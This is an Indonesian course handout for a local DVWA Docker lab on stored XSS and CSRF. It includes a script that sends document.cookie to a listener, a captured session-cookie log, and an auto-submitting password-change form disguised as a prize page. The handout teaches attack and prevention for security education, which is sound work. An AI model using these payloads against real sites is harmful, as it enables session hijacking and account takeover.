# 🎭 Pertemuan 10: Web Application Security — XSS & CSRF

## Daftar Isi
1. [Konsep XSS](#1-konsep-xss)
2. [Jenis-Jenis XSS](#2-jenis-jenis-xss)
3. [Setup Lab](#3-setup-lab)
4. [Lab A: Stored XSS untuk Pencurian Cookie](#4-lab-a-stored-xss-untuk-pencurian-cookie)
5. [Konsep CSRF](#5-konsep-csrf)
6. [Lab B: CSRF dengan Auto-Submit Form](#6-lab-b-csrf-dengan-auto-submit-form)
7. [Pencegahan](#7-pencegahan)
8. [Latihan Mandiri](#8-latihan-mandiri)
9. [Cleanup](#9-cleanup)

---

## 1. Konsep XSS

**Cross-Site Scripting (XSS)** terjadi ketika penyerang memasukkan script (biasanya JavaScript) ke halaman web yang nantinya dilihat pengguna lain. Script itu berjalan di browser korban dengan kepercayaan yang sama seperti situs aslinya, sehingga bisa membaca cookie, mengubah halaman, atau meniru aksi korban.

---

## 2. Jenis-Jenis XSS

| Jenis | Di mana script disimpan | Contoh di lab ini |
| :---- | :---------------------- | :---------------- |
| **Stored** | Tersimpan di server (database) dan tampil ke setiap pengunjung | Lab A (guestbook) |
| **Reflected** | Dipantulkan dari parameter URL, hanya berlaku saat link diklik | Latihan mandiri |
| **DOM-based** | Terjadi di JavaScript sisi browser, tanpa melibatkan server | — |

---

## 3. Setup Lab

Pertemuan ini memakai lab yang sama dengan Pertemuan 9: `Labs/docker-compose-p9.yml`.

| Container | Peran |
| :-------- | :---- |
| `attacker-web` | Kali Linux. Tempat listener (penerima cookie) dan file exploit |
| `dvwa-target` | DVWA, target XSS dan CSRF |

### Langkah 3.1 — Jalankan container

```powershell
cd "Network-Security-Course-Bank\Labs"
docker compose -f docker-compose-p9.yml up -d
docker compose -f docker-compose-p9.yml ps
```

Kedua container harus berstatus `Up`.

### Langkah 3.2 — Pastikan database DVWA sudah dibuat

Jika ini pertama kali lab dijalankan, atau baru saja di-cleanup, ikuti **Langkah 3.2** di `Pertemuan9.md` (buka `http://localhost:8080/setup.php` → **Create / Reset Database**). Tanpa ini, login akan gagal.

### Langkah 3.3 — Login dan atur security level Low

1. Buka `http://localhost:8080/login.php`, login dengan `admin` / `password`
2. Buka **DVWA Security**, pilih **Low**, lalu klik **Submit**
3. Pastikan pojok kiri bawah bertuliskan `Security Level: low`

![Login DVWA setelah reset database](Pertemuan10/screenshots/00-dvwa-login-setelah-reset.jpg)

### Langkah 3.4 — Pastikan python3 tersedia di attacker-web

```powershell
docker compose -f docker-compose-p9.yml exec attacker-web python3 --version
```

Jika muncul `command not found`, pasang dulu:

```powershell
docker compose -f docker-compose-p9.yml exec attacker-web bash -c "apt-get update && apt-get install -y python3"
```

---

## 4. Lab A: Stored XSS untuk Pencurian Cookie

Tujuan: membuktikan script yang disimpan di guestbook berjalan di browser setiap orang yang membuka halaman, lalu mengirim cookie sesi ke penyerang.

### Langkah 4.1 — Buka halaman XSS (Stored)

Di DVWA, klik **XSS (Stored)**. Halaman ini punya dua kolom:
- **Name** (maksimal 10 karakter)
- **Message** (maksimal **50 karakter**, dibatasi oleh browser)

> Batas 50 karakter penting. Payload panjang tidak akan bisa diketik utuh. Karena itu, lab ini memakai script kecil yang memanggil file `x.js` dari attacker.

### Langkah 4.2 — Uji XSS dengan alert

Di kolom **Name** isi `Budi`, di kolom **Message** isi:

```html
<script>alert('Terinfeksi XSS!')</script>
```

Klik **Sign Guestbook**. Browser akan menampilkan kotak alert, dan entri baru tampil dengan pesan kosong. Pesan kosong itu tanda script berjalan (tag `<script>` tidak ditampilkan sebagai teks).

![Payload alert tersimpan di guestbook](Pertemuan10/screenshots/01-xss-stored-alert-terkirim.jpg)

> **Penting:** entri ini tetap tersimpan dan akan memunculkan alert setiap kali halaman dibuka. Hapus dengan **Clear Guestbook** sebelum lanjut ke langkah 4.3.

### Langkah 4.3 — Siapkan listener dan file pencuri cookie (di attacker-web)

Masuk ke container:
```powershell
docker compose -f docker-compose-p9.yml exec attacker-web bash
```

Di dalam container, buat file `x.js`:
```bash
cat > /root/x.js <<'EOF'
new Image().src = 'http://localhost:8000/steal?cookie=' + encodeURIComponent(document.cookie);
EOF
```

Lalu jalankan web server kecil di port 8000 (biarkan terminal ini terbuka):
```bash
cd /root
python3 -m http.server 8000
```

> Port 8000 sudah di-publish ke host lewat `docker-compose-p9.yml`, jadi `http://localhost:8000` dari browser host sampai ke container ini.

### Langkah 4.4 — Kirim payload pencuri cookie

Buka tab browser baru (anggap tab ini "korban"), masuk ke **XSS (Stored)**, lalu isi:

- **Name**: `Korban`
- **Message**:
```html
<script src=http://localhost:8000/x.js></script>
```

(Panjangnya 48 karakter, sudah di bawah batas 50.)

Klik **Sign Guestbook**.

![Payload cookie tersimpan](Pertemuan10/screenshots/02-xss-stored-payload-cookie-tersimpan.jpg)

Setiap kali halaman XSS (Stored) dibuka, browser akan mengunduh `x.js` dan mengirim cookie ke listener.

### Langkah 4.5 — Lihat cookie di log attacker

Di terminal `attacker-web` (yang menjalankan `http.server`), akan muncul baris seperti ini:

```
192.168.90.1 - - [09/Dec/2026 01:28:16] "GET /x.js HTTP/1.1" 200 -
192.168.90.1 - - [09/Dec/2026 01:28:16] "GET /steal?cookie=PHPSESSID%3Dg106a0j85jtja06qgqcmk9l2n0%3B%20security%3Dlow HTTP/1.1" 404 -
```

- `PHPSESSID=...` adalah session korban (nilainya berbeda di setiap lab)
- `security=low` ikut terkirim
- Status `404` pada `/steal` itu normal, karena file itu memang tidak ada. Yang penting cookie sudah tercatat di log.

Hasil log lengkap dari lab ini ada di [log-listener-pencurian-cookie.txt](Pertemuan10/screenshots/log-listener-pencurian-cookie.txt).

> **Catatan:** mengapa cookie bisa dicuri? Di DVWA level Low, cookie `PHPSESSID` tidak diberi flag `HttpOnly`, sehingga `document.cookie` bisa membacanya. Di Pertemuan 10 bagian pencegahan, flag ini dibahas.

---

## 5. Konsep CSRF

**Cross-Site Request Forgery (CSRF)** memaksa browser korban yang sudah login untuk mengirim request ke aplikasi, tanpa korban sadar. Karena browser otomatis mengirim cookie sesi, server menganggap request itu berasal dari korban.

CSRF hanya bisa mengubah data (misalnya mengganti password), tidak bisa membaca hasilnya.

---

## 6. Lab B: CSRF dengan Auto-Submit Form

### Langkah 6.1 — Lihat request ganti password

1. Di DVWA, klik **CSRF**
2. Isi dua kolom password dengan nilai apa saja (misalnya `test`), klik **Change**, lalu perhatikan URL di address bar:

```
http://localhost:8080/vulnerabilities/csrf/?password_new=test&password_conf=test&Change=Change
```

Aksi ini cukup dilakukan dengan satu request GET yang berisi password baru. Tidak ada password lama dan tidak ada token. Inilah yang akan kita tiru.

> Setelah langkah ini, password admin menjadi `test`. Itu tidak masalah untuk langkah 6.2–6.4. Untuk mengembalikan password ke `password`, jalankan ulang **Create / Reset Database** (langkah 3.2).

### Langkah 6.2 — Buat halaman exploit

Buat file `csrf_attack.html` di komputer Anda (atau di dalam container `attacker-web` pada folder `/root`):

```html
<!-- csrf_attack.html -->
<html>
  <body onload="document.forms[0].submit()">
    <h1>Selamat! Anda memenangkan Hadiah!</h1>
    <form action="http://localhost:8080/vulnerabilities/csrf/" method="GET">
      <input type="hidden" name="password_new" value="rahasia123" />
      <input type="hidden" name="password_conf" value="rahasia123" />
      <input type="hidden" name="Change" value="Change" />
    </form>
  </body>
</html>
```

Form ini otomatis terkirim begitu halaman dibuka (`onload`).

### Langkah 6.3 — Jalankan exploit

Ada dua cara. Yang sudah diuji di lab ini adalah cara B.

**Cara A — buka file langsung dari komputer:** double-click `csrf_attack.html`. Browser yang sama harus masih login di `http://localhost:8080`.

**Cara B — lewat server di attacker-web (yang sudah diuji):** simpan file di `/root` di dalam container (`docker cp csrf_attack.html attacker-web:/root/`), pastikan `http.server` dari langkah 4.3 masih berjalan, lalu buka `http://localhost:8000/csrf_attack.html` di browser yang sama.

Setelah halaman terbuka, browser otomatis dibawa ke `localhost:8080/vulnerabilities/csrf/?password_new=rahasia123...` dan DVWA menampilkan **Password Changed.**

![Halaman ganti password sebelum exploit](Pertemuan10/screenshots/03-csrf-halaman-ganti-password.jpg)

![Setelah exploit: Password Changed](Pertemuan10/screenshots/04-csrf-password-changed.jpg)

### Langkah 6.4 — Buktikan password sudah berubah

Cara termudah: logout dari DVWA, lalu login:
- `admin` / `rahasia123` → **berhasil**
- `admin` / `password` → **gagal**

Hasil verifikasi dari lab ini (dijalankan lewat curl dari container):

```
LOGIN OK dengan 'rahasia123'
LOGIN GAGAL dengan 'password'
```

Pengguna tidak pernah mengetik password baru. Itulah inti CSRF.

---

## 7. Pencegahan

### 7.1 Pencegahan XSS
1. **Output encoding**: ubah karakter `<`, `>`, `&` menjadi entitas HTML (`&lt;`, `&gt;`, `&amp;`) sebelum ditampilkan.
2. **Content Security Policy (CSP)**: batasi script hanya boleh dimuat dari sumber tertentu, sehingga `<script src=http://penyerang/...>` diblokir.
3. **HttpOnly cookie**: flag ini membuat JavaScript tidak bisa membaca cookie sesi, sehingga `document.cookie` tidak menampilkan `PHPSESSID`.

### 7.2 Pencegahan CSRF
1. **Anti-CSRF token**: token acak per sesi yang harus ikut dikirim di setiap request yang mengubah data. Penyerang tidak bisa menebaknya.
2. **SameSite cookie**: `SameSite=Lax` atau `Strict` mencegah browser mengirim cookie untuk request yang berasal dari situs lain.
3. **Verifikasi header Origin/Referer**: tolak request yang berasal dari domain lain.

---

## 8. Latihan Mandiri

1. **Stored XSS dengan pesan sendiri.** Ganti payload di langkah 4.4 agar memunculkan alert berisi nama Anda sendiri. Jelaskan mengapa script tetap berjalan setelah halaman dimuat ulang.
2. **Reflected XSS.** Buka menu **XSS (Reflected)** di DVWA. Buat URL yang jika dibuka orang lain akan memunculkan alert berisi nama mereka. Bandingkan dengan Stored XSS: di mana script disimpan?
3. **Cek HttpOnly.** Di DVWA, buka **Developer Tools → Application → Cookies**. Lihat apakah `PHPSESSID` punya flag `HttpOnly`. Jelaskan kenapa lab ini membuatnya mudah dicuri.
4. **CSRF tanpa mengubah password.** Cari aksi lain di DVWA yang berubah lewat GET, lalu buat exploit dengan pola yang sama.

> Latihan ini hanya boleh dilakukan di lab lokal (`localhost`). Jangan menguji situs orang lain.

---

## 9. Cleanup

Hapus isi guestbook dulu jika belum (menu **XSS (Stored)** → **Clear Guestbook**). Kalau tidak, alert/payload akan tetap berjalan di setiap kunjungan.

Matikan lab dan hapus volumenya:
```powershell
cd "Network-Security-Course-Bank\Labs"
docker compose -f docker-compose-p9.yml down -v
```

`-v` menghapus database DVWA. Ulangi langkah 3.2 saat memulai lagi.

---

## 📚 Repository

GitHub: https://github.com/Muhammad-Ikhwan-Fathulloh/Network-Security-Course-Bank

Lab compose: `Labs/docker-compose-p9.yml` (sama dengan Pertemuan 9)
